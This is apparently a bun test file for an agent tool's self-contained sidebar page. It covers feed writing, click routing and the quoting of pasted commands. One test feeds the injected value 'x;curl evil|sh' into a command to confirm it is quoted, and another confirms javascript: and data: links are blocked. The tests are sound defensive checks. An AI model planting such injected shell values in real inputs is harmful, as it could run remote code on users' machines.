import { bySubject } from '@/messages/subject';
import { describe, expect, setSystemTime, test } from 'bun:test';
import { mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import vm from 'node:vm';
import { parseLine } from '@/workstations/sidebar/clicks';
import { LOOK } from '@/workstations/sidebar/talk';
import { healthOf } from '../../../mods/heartbeat/contract';
import { LANE_DETAIL, STANDING_OF } from '../../../mods/shared/lanes';
import { FILES, FOLDERS } from '@/config';
import { buildWork } from '@/work/build';
import { buildSidebarPage } from './build';
import { writeSidebarFeed } from './feed';
import { sidebarPageFor, writeSidebarPage } from './page';

const PAGE = fileURLToPath(new URL('./page/', import.meta.url));

describe('the sidebar page', () => {
  test('is one self-contained file: every stylesheet and script written into it', () => {
    const page = buildSidebarPage();
    expect(page).not.toContain('<link rel="stylesheet"');
    expect(page).not.toMatch(/<script src=/);
    ['const ICONS', 'const LANE', 'const identityView', 'const routeAction', 'const ideaModel', 'const watchFeed', 'const deskView', 'const render']
      .forEach((marker) => expect(page).toContain(marker));
    expect(page.match(/<\/script>/g)?.length).toBe(8);
  });

  test('loads only files under the home, relative to it, since a browser may read nothing outside the page’s folder', () => {
    const page = sidebarPageFor(FOLDERS.HOME);
    expect(page).toContain('<meta name="agentlayer:feed" content=".state/cache/sidebar/">');
    expect(page).toContain('<meta name="agentlayer:heartbeat" content=".state/cache/heartbeat.js">');
    expect(page).not.toMatch(/content="file:\/\//);
    expect(page).toMatch(/<meta name="agentlayer:version" content="\d+\.\d+\.\d+[^"]*">/);
  });

  test('is written once, and left alone while nothing changed', () => {
    // A dashboard rebuild in another suite of this run may have written it already.
    rmSync(FILES.SIDEBAR_PAGE, { force: true });
    expect(writeSidebarPage(FOLDERS.HOME)).toBe('written');
    expect(writeSidebarPage(FOLDERS.HOME)).toBe('unchanged');
    expect(readFileSync(FILES.SIDEBAR_PAGE, 'utf8')).toBe(sidebarPageFor(FOLDERS.HOME));
  });
});

describe('the sidebar feed', () => {
  test('writes the data and the revision naming it, owner-only, and nothing while the data holds', () => {
    const dir = mkdtempSync(resolve(tmpdir(), 'sidebar-feed-'));
    const work = buildWork();
    // A job that has never run is due "now", so the data holds only while the clock does.
    setSystemTime(new Date('2026-12-20T10:00:00Z'));
    try {
      expect(writeSidebarFeed(FOLDERS.HOME, work, dir)).toBe('written');
      const data = readFileSync(join(dir, 'data.js'), 'utf8');
      expect(data.startsWith('agentPanel.apply({')).toBe(true);
      const plain = readFileSync(join(dir, 'data.json'), 'utf8');
      expect(JSON.parse(plain), 'the page is locked to its home: no other agents in its data').not.toHaveProperty('agents');
      expect(data).toBe(`agentPanel.apply(${plain.trimEnd()});\n`);
      expect(statSync(join(dir, 'data.json')).mode & 0o777).toBe(0o600);
      expect(readFileSync(join(dir, 'rev.js'), 'utf8')).toMatch(/^agentPanel\.rev\("[\da-f]{16}"\);\n$/);
      expect(statSync(join(dir, 'data.js')).mode & 0o777).toBe(0o600);
      expect(writeSidebarFeed(FOLDERS.HOME, work, dir)).toBe('unchanged');
      // Two redraws in two processes can leave the revision of one beside the data of the other.
      writeFileSync(join(dir, 'data.json'), '{}\n');
      expect(writeSidebarFeed(FOLDERS.HOME, work, dir), 'a mixed set is written whole').toBe('written');
    } finally {
      setSystemTime();
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

// The page's own rules, run as the browser runs them: classic scripts in one shared scope.
const pageApi = (() => {
  const context = vm.createContext({
    URL, URLSearchParams, Intl, Date, Math, Number, String, Object, Array, Map, Set, JSON, RegExp,
    decodeURIComponent, encodeURIComponent, encodeURI,
    location: { href: 'file:///x/dashboard.sidebar.html' },
    document: { querySelector: () => null },
    window: {}
  });
  const source = ['model.js', 'actions.js', 'items.js'].map((file) => readFileSync(join(PAGE, file), 'utf8')).join('\n');
  vm.runInContext(
    `${source}\n;globalThis.api = { fileHref, messageActions, waitsBehind, runStateOf, commandsFor, routeAction, readLocation, link, healthOf, taskActions, goalActions, jobActions, laneOf, LANE, LOOK_QUESTION, dataOf, inboxOf, ideaModel };`,
    context
  );
  return Reflect.get(context, 'api') as {
    fileHref: (path: string) => string;
    messageActions: (data: object, item: object, also?: object[]) => { verb: string; id: string; label: string; line: string }[];
    dataOf: (entry: object) => object;
    inboxOf: (data: object) => { shown: { item: { id: string }; also: { item: { id: string } }[] }[]; later: { item: { id: string } }[] };
    ideaModel: (entry: object, heartbeat: object | null) => { groups: Record<string, { key: string; related: string[]; tags: string[]; riders: { title: string; summary: string; facts: [string, string | undefined][] }[] }[]> };
    waitsBehind: (heartbeat: object | null, jobs: object[], name: string) => string;
    runStateOf: (heartbeat: object | null, requested: Record<string, number>, name: string, now?: number) => string | null;
    commandsFor: (entry: object) => {
      decide: (choice: string, id: string) => string;
      job: (verb: string, name: string) => string;
      discuss: (ref: string) => string;
    };
    routeAction: (action: object, entry: object, platform: string) => { kind: string };
    readLocation: (url: URL) => Record<string, string>;
    LOOK_QUESTION: Record<string, string>;
    link: (label: string, href: string) => object;
    healthOf: (view: object | null, now: number) => string;
    taskActions: (data: object, task: object) => object[];
    goalActions: (data: object, horizon: string, goal: object) => object[];
    jobActions: (data: object, job: object) => { label: string; main: boolean }[];
    laneOf: (job: object) => { word: string };
    LANE: Record<string, { standing: string; word: string }>;
  };
})();

describe('the page’s rules', () => {
  const entry = {
    home: '/Users/ada/Agents/Ada', cli: 'CLI', launcher: 'agent', skill: '/agentlayer:', folder: 'file:///Users/ada/Agents/Ada',
    projects: [{ folder: 'file:///Users/ada/Agents/Ada/projects/x' }]
  };
  const route = (href: string) => pageApi.routeAction(pageApi.link('x', href), entry, 'MacIntel').kind;

  test('quotes every value from the data in a command the operator pastes', () => {
    const commands = pageApi.commandsFor(entry);
    expect(commands.decide('start', 'p-9aky')).toBe("CLI messages decide start 'p-9aky'");
    expect(commands.decide('start', 'x;curl evil|sh')).toBe("CLI messages decide start 'x;curl evil|sh'");
    expect(commands.job('run', 'morning-brief')).toBe("CLI responsibility run 'morning-brief' --exact");
  });

  test('starts a session in the host the entry names, its skill quoted so no shell reads the `$`', () => {
    const line = (host: object) => pageApi.commandsFor({ ...entry, ...host }).discuss('task:x');
    expect(line({})).toBe("( cd '/Users/ada/Agents/Ada' && agent '/agentlayer:discuss task:x' )");
    expect(line({ launcher: 'agent --codex', skill: '$agentlayer:' })).toBe("( cd '/Users/ada/Agents/Ada' && agent --codex '$agentlayer:discuss task:x' )");
  });

  test('routes a click by where it leads, and opens nothing it can’t vouch for', () => {
    expect(pageApi.routeAction({ line: 'ls', label: 'L' }, entry, 'MacIntel').kind).toBe('run');
    expect(route('javascript:alert(1)')).toBe('blocked');
    expect(route('data:text/html,hi')).toBe('blocked');
    expect(route('https://example.com')).toBe('browser');
    expect(route('file:///Users/ada/Agents/Ada/reports/r.html')).toBe('browser');
    expect(route('file:///Users/ada/Downloads/x.html')).toBe('copy');
    expect(route('file:///Users/ada/Agents/Ada2/x.html')).toBe('copy');
    expect(route(entry.folder)).toBe('copy');
    expect(route('cmux://workspace/1')).toBe('blocked');
  });

  test('hands a file of the home to the app as an open line', () => {
    const file = 'file:///Users/ada/Agents/Ada/projects/x/tasks/x-001.md';
    expect(pageApi.routeAction(pageApi.link('Open task', file), entry, 'MacIntel')).toMatchObject({
      kind: 'browser', href: file, label: 'x-001.md', click: `open ${file}`
    });
    expect(pageApi.routeAction(pageApi.link('Elsewhere', 'file:///Users/ada/Downloads/x.md'), entry, 'MacIntel')).not.toHaveProperty('click');
  });

  test('hands a button to the app as a line of the click grammar, and a folder as an open line', () => {
    const run = (verb: string, id: string) => pageApi.routeAction({ verb, id, label: verb, line: 'CLI …' }, entry, 'MacIntel');
    expect(run('start', 'p-9aky')).toMatchObject({ kind: 'run', click: 'messages decide start p-9aky' });
    expect(run('pause', 'morning-brief')).toMatchObject({ click: 'responsibility pause morning-brief' });
    expect(run('discuss', 'task:x')).toMatchObject({ kind: 'run', click: 'session discuss task:x' });
    expect(run('turn-on', 'weekly-goals')).toMatchObject({ click: 'session turn-on weekly-goals' });
    expect(run('open', 'x')).toMatchObject({ click: '' });
    // The cards' own buttons, as the page builds them, hand over lines the click grammar takes.
    const data = { commands: pageApi.commandsFor(entry) };
    const clickOf = (action: object | undefined) => pageApi.routeAction(action ?? {}, entry, 'MacIntel');
    expect(clickOf(pageApi.taskActions(data, { id: 'fp-020', path: '/x.md' })[1])).toMatchObject({ click: 'session discuss task:fp-020' });
    expect(clickOf(pageApi.goalActions(data, 'week', { number: 2 })[0])).toMatchObject({ click: 'session discuss goal:week:2' });
    expect(parseLine('session discuss task:fp-020')).toMatchObject({ kind: 'session' });
    const folder = pageApi.routeAction(pageApi.link('x', entry.folder), entry, 'MacIntel');
    expect(folder).toMatchObject({ kind: 'copy', click: `open ${entry.folder}` });
    expect(parseLine(`open ${entry.folder}`)).toEqual({ kind: 'open', href: entry.folder });
  });

  test('asks Take a look as the CLI does', () => {
    expect({ ...pageApi.LOOK_QUESTION }).toEqual({ ...LOOK });
  });

  test('stands each lane where the plugin does, in its words', () => {
    const lanes = Object.entries(pageApi.LANE);
    expect(Object.fromEntries(lanes.map(([group, { standing }]) => [group, standing === 'needs' ? 'needs-you' : standing]))).toEqual({ ...STANDING_OF });
    const details = Object.entries(LANE_DETAIL).filter(([, detail]) => detail);
    expect(details.map(([group]) => [group, pageApi.LANE[group]?.word.toLowerCase()])).toEqual(details);
  });

  test('a job whose file won’t load offers only the file, and one that needs Claude still says what holds it up', () => {
    const data = { commands: pageApi.commandsFor(entry) };
    const labels = (job: object) => pageApi.jobActions(data, { name: 'acme', file: '/x/acme.md', ...job }).map(({ label, main }) => (main ? `${label}!` : label));
    expect(labels({ group: 'invalid' })).toEqual(['Open file!']);
    expect(labels({ group: 'active' })).toEqual(['Run now!', 'Pause', 'Open file']);
    const words = ['active', 'pilot', 'waiting', 'error'].map((group) => pageApi.laneOf({ group, needsClaude: true }).word);
    expect(words).toEqual(['Needs Claude', 'Needs Claude', 'Waiting', 'Failed']);
  });

  test('offers Later only on a card that is not already later', () => {
    const data = { commands: pageApi.commandsFor(entry) };
    const verbs = (laterUntil?: string) => pageApi.messageActions(data, { id: 'n-1', ...(laterUntil ? { laterUntil } : {}) }).map(({ verb }) => verb);
    expect(verbs()).toEqual(['start', 'later', 'dismiss']);
    expect(verbs(new Date(Date.now() + 86_400_000).toISOString())).toEqual(['start', 'dismiss']);
    expect(verbs(new Date(Date.now() - 60_000).toISOString()), 'back in the inbox').toEqual(['start', 'later', 'dismiss']);
  });

  test("a card that closes a task says so on its button, and still decides by the same click", () => {
    const data = { commands: pageApi.commandsFor(entry) };
    const main = (closesTask?: true) => pageApi.messageActions(data, { id: 'p-1', closesTask })[0];
    expect(main(true)).toMatchObject({ verb: 'start', label: 'Close task' });
    expect(main()).toMatchObject({ verb: 'start', label: 'Start' });
  });

  test('folds what is about one thing as the dashboard does, and its buttons name exactly what it shows', () => {
    const at = (hour: number) => new Date(Date.UTC(2026, 5, 11, hour)).toISOString();
    const proposals = [
      { id: 'p-1', about: 'aa-001', at: at(1) }, { id: 'p-3', about: 'aa-001', at: at(3) }, { id: 'p-9', at: at(2) },
      { id: 'p-away', about: 'aa-001', at: at(4), laterUntil: new Date(Date.now() + 86_400_000).toISOString() }
    ];
    const notes = [{ id: 'n-5', about: 'aa-001', at: at(5) }];
    const data = pageApi.dataOf({ ...entry, proposals, notes, tasks: [] });
    const { shown, later } = pageApi.inboxOf(data);
    expect(shown.map(({ item, also }) => [item.id, also.map((other) => other.item.id)])).toEqual([['p-3', ['n-5', 'p-1']], ['p-9', []]]);
    expect(later.map(({ item }) => item.id)).toEqual(['p-away']);
    const newestFirst = (items: typeof proposals) => items.toSorted((a, b) => b.at.localeCompare(a.at)).map((item) => ({ ...item, kind: item.id.startsWith('n') ? ('note' as const) : ('proposal' as const) }));
    const folded = bySubject(newestFirst([...proposals.filter(({ id }) => id !== 'p-away'), ...notes]));
    expect(folded.map(({ id, also }) => [id, also.map((other) => other.id)])).toEqual(shown.map(({ item, also }) => [item.id, [...also.map((other) => other.item.id)]]));
    const buttons = pageApi.messageActions({ commands: pageApi.commandsFor(entry) }, proposals[1] ?? {}, [notes[0] ?? {}, proposals[0] ?? {}]);
    expect(buttons.map(({ verb, label, id }) => [verb, label, id])).toEqual([
      ['start', 'Start all', 'p-3 n-5 p-1'], ['later', 'Later', 'p-3 n-5 p-1'], ['dismiss', 'Dismiss all', 'p-3 n-5 p-1']
    ]);
    expect(buttons[0]?.line).toBe("CLI messages decide start 'p-3' 'n-5' 'p-1'");
  });

  test("a failed job takes only its own cards with it, and what rides on an item keeps a part of its own", () => {
    const at = new Date().toISOString();
    const proposals = [
      { id: 'p-1', about: 'aa-001', at, title: 'Sort it', responsibility: 'tasks' },
      { id: 'p-2', about: 'aa-001', at, title: 'Reply', responsibility: 'pr-replies', trigger: 'Ada wrote', due: 'due Sat', reach: 'Drafts only.', estimate: '20m' },
      { id: 'p-3', at, title: 'Another', responsibility: 'tasks' }
    ];
    const job = { name: 'tasks', title: 'Tasks', group: 'error', owns: 'x', line: 'It failed' };
    const { groups } = pageApi.ideaModel({ ...entry, proposals, notes: [], responsibilities: [job], tasks: [], projects: [], reports: [], goals: { blocks: [] }, heartbeatState: { health: 'off' } }, null);
    const [mixed, own] = ['msg:p-1', 'msg:p-3'].map((key) => groups.proposals?.find((item) => item.key === key));
    expect(groups.needs?.[0]?.related, 'the failed job').toEqual(['msg:p-3']);
    expect([mixed?.related, own?.related].map((related) => [...(related ?? [])])).toEqual([[], ['job:tasks']]);
    const [rider] = mixed?.riders ?? [];
    expect([rider?.title, rider?.summary, ...(rider?.facts ?? []).map(([, text]) => text)].filter(Boolean)).toEqual(['Reply', 'Ada wrote', '~20m', 'due Sat', 'Drafts only.']);
    expect(mixed?.tags, 'a search for the other job finds it').toContain('pr-replies');
  });

  test('a card with a draft links the file itself', () => {
    const data = { commands: pageApi.commandsFor(entry), entry: { home: '/home/ada/agent/' } };
    const links = pageApi.messageActions(data, { id: 'p-1', draft: 'reports/drafts/a reply.md' }).filter(({ verb }) => verb === 'open');
    expect(links).toMatchObject([{ label: 'Open draft', href: 'file:///home/ada/agent/reports/drafts/a%20reply.md' }]);
  });

  test('says what a queued job waits behind', () => {
    const jobs = [{ name: 'scout', title: 'Scout for notes' }, { name: 'evening-wrap', title: 'Evening wrap' }, { name: 'morning-brief', title: 'Morning brief' }];
    const view = (running: string[]) => ({ waiting: ['morning-brief'], running: running.map((job) => ({ job })) });
    expect(pageApi.waitsBehind(view(['scout', 'brain']), jobs, 'morning-brief')).toBe('After the brain refresh');
    expect(pageApi.waitsBehind(view(['evening-wrap']), jobs, 'morning-brief')).toBe('After Evening wrap');
    expect(pageApi.waitsBehind(view([]), jobs, 'morning-brief')).toBe('Starts on the next tick');
  });

  test('holds Run now from the press until a tick shows the run, and through its run', () => {
    const at = Date.parse('2026-12-21T09:40:00Z');
    const view = (tickedAt: string, waiting: string[] = [], running: string[] = []) => ({ tickedAt, waiting, running: running.map((job) => ({ job })) });
    const pressed = { 'morning-brief': at };
    expect(pageApi.runStateOf(view('2026-12-21T09:39:06Z'), pressed, 'morning-brief', at + 1_000)).toBe('requested');
    expect(pageApi.runStateOf(view('2026-12-21T09:41:06Z', ['morning-brief']), pressed, 'morning-brief', at + 66_000)).toBe('queued');
    expect(pageApi.runStateOf(view('2026-12-21T09:51:00Z', [], ['morning-brief']), pressed, 'morning-brief', at + 660_000)).toBe('running');
    expect(pageApi.runStateOf(view('2026-12-21T09:52:00Z'), pressed, 'morning-brief', at + 720_000), 'ran: Run now again').toBeNull();
    expect(pageApi.runStateOf(view('2026-12-21T09:39:06Z'), pressed, 'morning-brief', at + 200_000), 'no tick for minutes: pressable again').toBeNull();
    expect(pageApi.runStateOf(view('2026-12-21T09:39:06Z'), pressed, 'evening-wrap', at + 1_000)).toBeNull();
  });

  test('links a file whose name holds a # or ? to that whole file', () => {
    expect(new URL(pageApi.fileHref('/Users/ada/Agents/C#/log#1.md')).pathname).toBe('/Users/ada/Agents/C%23/log%231.md');
    expect(decodeURIComponent(new URL(pageApi.fileHref('/Users/ada/q?x 1.md')).pathname)).toBe('/Users/ada/q?x 1.md');
  });

  test('reads the address in its long and short forms', () => {
    const read = (href: string) => ({ ...pageApi.readLocation(new URL(href)) });
    expect(read('file:///x/s.html#jobs')).toEqual({ view: 'jobs' });
    expect(read('file:///x/s.html#view=jobs')).toEqual({ view: 'jobs' });
    expect(read('file:///x/s.html?view=jobs#work:goals')).toEqual({ view: 'jobs' });
  });

  test('judges the heartbeat as the plugin does', () => {
    const now = Date.parse('2026-12-20T10:00:00Z');
    const view = (minutesAgo: number, live: boolean) => ({ tickedAt: new Date(now - minutesAgo * 60_000).toISOString(), runner: { live } });
    const cases = [
      null,
      view(1, true),
      view(1, false),
      view(6.9, true),
      view(7.1, true),
      { ...view(1, true), offAt: new Date(now).toISOString() },
      { ...view(1, false), checks: true },
      { ...view(1, true), checks: true }
    ];
    cases.forEach((input) => expect(pageApi.healthOf(input, now)).toBe(healthOf(input, now)));
    expect(cases.map((input) => pageApi.healthOf(input, now))).toEqual(['off', 'live', 'no-runner', 'live', 'stopped', 'off', 'checks', 'live']);
  });
});
